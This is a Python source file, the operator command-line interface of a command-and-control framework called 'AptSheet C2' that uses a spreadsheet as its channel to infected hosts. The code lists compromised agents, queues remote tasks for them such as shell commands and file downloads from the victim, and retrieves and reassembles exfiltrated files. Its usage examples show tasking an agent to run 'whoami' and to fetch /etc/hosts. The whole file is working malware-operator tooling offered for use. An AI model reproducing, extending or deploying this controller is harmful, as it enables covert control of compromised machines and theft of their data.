#!/usr/bin/env python3
"""
C2 CLI - Command-line interface for operator
"""
import sys
import argparse
from pathlib import Path
sys.path.append(str(Path(__file__).parent.parent))

from common.config import MASTER_SHEET_ID, C2_CREDENTIALS
from common.utils import get_timestamp, generate_task_id
from common.sheet_manager import MasterSheetManager
from agent_session import AgentSession
from file_reconstructor import FileReconstructor


class C2CLI:
    """Command-line interface for C2 operations"""

    def __init__(self):
        self.master_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
        self.file_reconstructor = FileReconstructor()

    def list_agents(self):
        """List all registered agents"""
        agents = self.master_manager.get_all_agents()

        if not agents:
            print("\n[·] No agents registered\n")
            return

        print(f"\n{'=' * 100}")
        print(f"{'Agent ID':<12} {'Hostname':<20} {'OS':<25} {'Status':<10} {'Last Beacon':<20}")
        print(f"{'=' * 100}")

        for agent in agents:
            agent_id = agent.get('Agent_ID', '')[:8]
            hostname = agent.get('Hostname', 'unknown')[:20]
            os_info = agent.get('OS', 'unknown')[:25]
            status = agent.get('Status', 'unknown')
            last_beacon = agent.get('Last_Beacon', 'never')[:20]

            print(f"{agent_id:<12} {hostname:<20} {os_info:<25} {status:<10} {last_beacon:<20}")

        print(f"{'=' * 100}")
        print(f"Total: {len(agents)} agent(s)\n")

    def show_agent(self, agent_id: str):
        """Show detailed info for specific agent"""
        agents = self.master_manager.get_all_agents()

        # Find agent
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        # Create session
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        print(f"\n{'=' * 80}")
        print(f"AGENT DETAILS")
        print(f"{'=' * 80}")
        print(f"Agent ID:     {session.agent_id}")
        print(f"Sheet ID:     {session.sheet_id}")
        print(f"Hostname:     {session.hostname}")
        print(f"OS:           {session.os_info}")
        print(f"Status:       {agent.get('Status')}")
        print(f"First Seen:   {session.first_seen}")
        print(f"Last Beacon:  {agent.get('Last_Beacon')}")

        # Get heartbeats
        print(f"\n--- Recent Heartbeats ---")
        heartbeats = session.get_heartbeats(5)
        if heartbeats:
            for hb in heartbeats[-5:]:
                print(f"  {hb.get('Timestamp')} | CPU: {hb.get('CPU_Percent')}% | MEM: {hb.get('Memory_Percent')}%")
        else:
            print("  No heartbeats recorded")

        # Get tasks
        print(f"\n--- Tasks ---")
        tasks = session.get_all_tasks()
        if tasks:
            for task in tasks[-10:]:
                status_icon = {
                    'pending': '⏳',
                    'running': '▶',
                    'completed': '✓',
                    'failed': '✗'
                }.get(task.get('Status'), '?')

                print(f"  {status_icon} [{task.get('Task_ID')}] {task.get('Command')} {task.get('Args')}")
                if task.get('Result'):
                    print(f"     Result: {task.get('Result')}")
        else:
            print("  No tasks")

        print(f"{'=' * 80}\n")

    def task_agent(self, agent_id: str, command: str, args: str = ''):
        """Create task for agent"""
        agents = self.master_manager.get_all_agents()

        # Find agent
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        # Create session
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        # Create task
        task_id = generate_task_id()
        timestamp = get_timestamp()

        try:
            session.create_task(task_id, command, args, timestamp)

            print(f"\n[+] Task created successfully")
            print(f"    Task ID:  {task_id}")
            print(f"    Agent:    {session.hostname} ({session.agent_id[:8]})")
            print(f"    Command:  {command}")
            print(f"    Args:     {args}")
            print(f"    Created:  {timestamp}")
            print(f"\n[*] Agent will execute on next poll\n")

        except Exception as e:
            print(f"\n[!] Failed to create task: {e}\n")

    def retrieve_files(self, agent_id: str = None):
        """Retrieve and reconstruct files from agent(s)"""
        agents = self.master_manager.get_all_agents()

        # Filter by agent_id if provided
        if agent_id:
            agents = [a for a in agents if a.get('Agent_ID', '').startswith(agent_id)]

        if not agents:
            print(f"\n[!] No agents found\n")
            return

        print(f"\n[*] Retrieving files from {len(agents)} agent(s)...\n")

        total_reconstructed = 0

        for agent in agents:
            print(f"\n--- Agent: {agent.get('Hostname')} ({agent.get('Agent_ID', '')[:8]}) ---")

            session = AgentSession(
                agent_id=agent.get('Agent_ID'),
                sheet_id=agent.get('Sheet_ID'),
                hostname=agent.get('Hostname'),
                os_info=agent.get('OS'),
                first_seen=agent.get('First_Seen')
            )

            # Get exfiltration data
            exfil_data = session.get_exfil_data()

            if not exfil_data:
                print("  No data to retrieve")
                continue

            # Reconstruct all sessions
            results = self.file_reconstructor.reconstruct_all(exfil_data, agent.get('Agent_ID'))

            reconstructed = sum(1 for path in results.values() if path is not None)
            total_reconstructed += reconstructed

            print(f"  Reconstructed: {reconstructed} file(s)")

        print(f"\n[+] Total reconstructed: {total_reconstructed} file(s)\n")

    def list_files(self):
        """List all reconstructed files"""
        files = self.file_reconstructor.list_reconstructed_files()

        if not files:
            print("\n[·] No reconstructed files\n")
            return

        print(f"\n{'=' * 100}")
        print(f"{'Filename':<60} {'Size':<15}")
        print(f"{'=' * 100}")

        for f in files:
            print(f"{f['filename']:<60} {f['size_human']:<15}")

        print(f"{'=' * 100}")
        print(f"Total: {len(files)} file(s)\n")


def main():
    """Main CLI entry point"""
    parser = argparse.ArgumentParser(
        description='AptSheet C2 CLI - Command & Control Interface',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Commands:
  list              List all registered agents
  show AGENT_ID     Show detailed info for an agent
  task AGENT_ID     Create task for agent
  retrieve          Retrieve and reconstruct files
  files             List reconstructed files

Examples:
  # List all agents
  python cli.py list

  # Show agent details
  python cli.py show a1b2c3d4

  # Task agent to download file
  python cli.py task a1b2c3d4 download /etc/hosts

  # Task agent to run shell command
  python cli.py task a1b2c3d4 shell "whoami"

  # Retrieve files from all agents
  python cli.py retrieve

  # Retrieve files from specific agent
  python cli.py retrieve --agent a1b2c3d4

  # List reconstructed files
  python cli.py files
        '''
    )

    subparsers = parser.add_subparsers(dest='command', help='Command to execute')

    # list command
    subparsers.add_parser('list', help='List all agents')

    # show command
    show_parser = subparsers.add_parser('show', help='Show agent details')
    show_parser.add_argument('agent_id', help='Agent ID (can be partial)')

    # task command
    task_parser = subparsers.add_parser('task', help='Create task for agent')
    task_parser.add_argument('agent_id', help='Agent ID (can be partial)')
    task_parser.add_argument('cmd', help='Command (download, shell, sysinfo, ls, pwd)')
    task_parser.add_argument('args', nargs='?', default='', help='Command arguments')

    # retrieve command
    retrieve_parser = subparsers.add_parser('retrieve', help='Retrieve and reconstruct files')
    retrieve_parser.add_argument('--agent', help='Specific agent ID (optional)')

    # files command
    subparsers.add_parser('files', help='List reconstructed files')

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        return

    cli = C2CLI()

    # Execute command
    if args.command == 'list':
        cli.list_agents()

    elif args.command == 'show':
        cli.show_agent(args.agent_id)

    elif args.command == 'task':
        cli.task_agent(args.agent_id, args.cmd, args.args)

    elif args.command == 'retrieve':
        cli.retrieve_files(args.agent)

    elif args.command == 'files':
        cli.list_files()


if __name__ == '__main__':
    main()
